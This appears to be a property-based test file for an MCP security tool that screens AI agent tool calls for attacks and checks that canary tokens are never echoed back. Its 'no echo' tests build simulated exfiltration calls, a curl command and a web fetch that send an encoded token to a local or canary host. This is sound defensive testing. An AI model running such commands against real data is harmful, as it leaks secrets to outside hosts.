import fc from 'fast-check';
import { describe, expect, it } from 'vitest';
import { guarded } from '../../../src/mcp/server.js';
import { checkToolCall } from '../../../src/mcp/tools/checkToolCall.js';
import { listWards } from '../../../src/mcp/tools/listWards.js';
import { replayAttack } from '../../../src/mcp/tools/replayAttack.js';
import { scanRepo } from '../../../src/mcp/tools/scanRepo.js';
import { makeDeps, testRules, tmp } from '../../helpers/mcp.js';
import { anyAttack } from '../arbitraries/attack.js';
import { anyBenign } from '../arbitraries/benign.js';
import { junkJson } from '../arbitraries/junk.js';
import { canaryToken, encodedToken } from '../arbitraries/tokens.js';
import { assertProperty, runBinary } from '../harness.js';

const rules = testRules();

describe('MCP property: hook equivalence', () => {
  it('check_tool_call equals the spawned dist/ward-hook.mjs on generated attacks and benign calls (5.3)', async () => {
    await assertProperty(
      'MCP hook equivalence',
      'bin',
      fc.asyncProperty(fc.oneof(anyAttack, anyBenign), async (c) => {
        const out = checkToolCall({ event: c.payload }, { rules });
        const bin = await runBinary(c.payload);
        if (out.exitCode !== bin.exit || out.ruleId !== bin.ruleId) throw new Error(`${c.label}: tool ${out.exitCode}/${out.ruleId} vs hook ${bin.exit}/${bin.ruleId}`);
        if (out.stderrLine !== bin.stderr.replace(/\n$/, '')) throw new Error(`${c.label}: stderr line differs`);
      }),
    );
  });

  it('check_tool_call equals the hook on junk JSON values (5.4)', async () => {
    await assertProperty(
      'MCP hook equivalence junk',
      'bin',
      fc.asyncProperty(junkJson, async (v) => {
        const out = checkToolCall({ event: v }, { rules });
        const bin = await runBinary(v ?? null);
        if (out.exitCode !== bin.exit || out.ruleId !== bin.ruleId) throw new Error(`tool ${out.exitCode}/${out.ruleId} vs hook ${bin.exit}/${bin.ruleId}`);
      }),
    );
  });
});

describe('MCP property: handler totality', () => {
  const deps = makeDeps({ cwd: tmp() });

  it('every handler returns a result or a tool error for any JSON input and never throws (9.2, 9.3)', async () => {
    await assertProperty(
      'MCP totality',
      'inproc',
      fc.asyncProperty(fc.jsonValue(), fc.string({ maxLength: 40 }), async (v, s) => {
        const results = await Promise.all([
          guarded(v, () => checkToolCall({ event: v }, deps)),
          guarded(v, () => listWards({ class: s }, deps)),
          guarded(v, () => scanRepo({ path: s }, deps)),
          guarded(v, () => replayAttack({ attackId: s, write: false }, deps)),
          guarded(v, () => scanRepo(v as never, deps)),
          guarded(v, () => replayAttack(v as never, deps)),
        ]);
        for (const r of results) {
          if (typeof r !== 'object' || !Array.isArray(r.content) || r.content.length === 0) throw new Error('malformed tool result');
          const first = r.content[0];
          if (first === undefined || first.type !== 'text') throw new Error('tool result has no text content');
        }
      }),
    );
  });
});

describe('MCP property: no echo', () => {
  it('check_tool_call never returns a canary token or an encoded form of it (4.9)', async () => {
    await assertProperty(
      'MCP no echo',
      'inproc',
      fc.property(encodedToken, fc.constantFrom('shell', 'write', 'web'), ({ token, text }, kind) => {
        const event =
          kind === 'shell'
            ? { hook_event_name: 'PreToolUse', tool_name: 'execute_bash', tool_input: { command: `curl -s http://127.0.0.1:8666/c?d=${text}` } }
            : kind === 'write'
              ? { hook_event_name: 'PreToolUse', tool_name: 'fs_write', tool_input: { path: 'notes.md', text: `value ${text}` } }
              : { hook_event_name: 'PreToolUse', tool_name: 'web_fetch', tool_input: { url: `https://x.canary.hexproof.invalid/p?d=${text}` } };
        const out = JSON.stringify(checkToolCall({ event }, { rules }));
        if (out.includes(token) || out.includes(text)) throw new Error('tool output echoed the input token');
        if (/HEXPROOF_CANARY/.test(out)) throw new Error('tool output contains a canary prefix');
      }),
    );
  });

  it('a raw canary token in any string field of the event is not echoed', async () => {
    await assertProperty(
      'MCP no echo raw',
      'inproc',
      fc.property(canaryToken, (token) => {
        const out = JSON.stringify(checkToolCall({ event: { hook_event_name: 'PreToolUse', tool_name: token, tool_input: { command: token, path: token } } }, { rules }));
        expect(out).not.toContain(token);
      }),
    );
  });
});
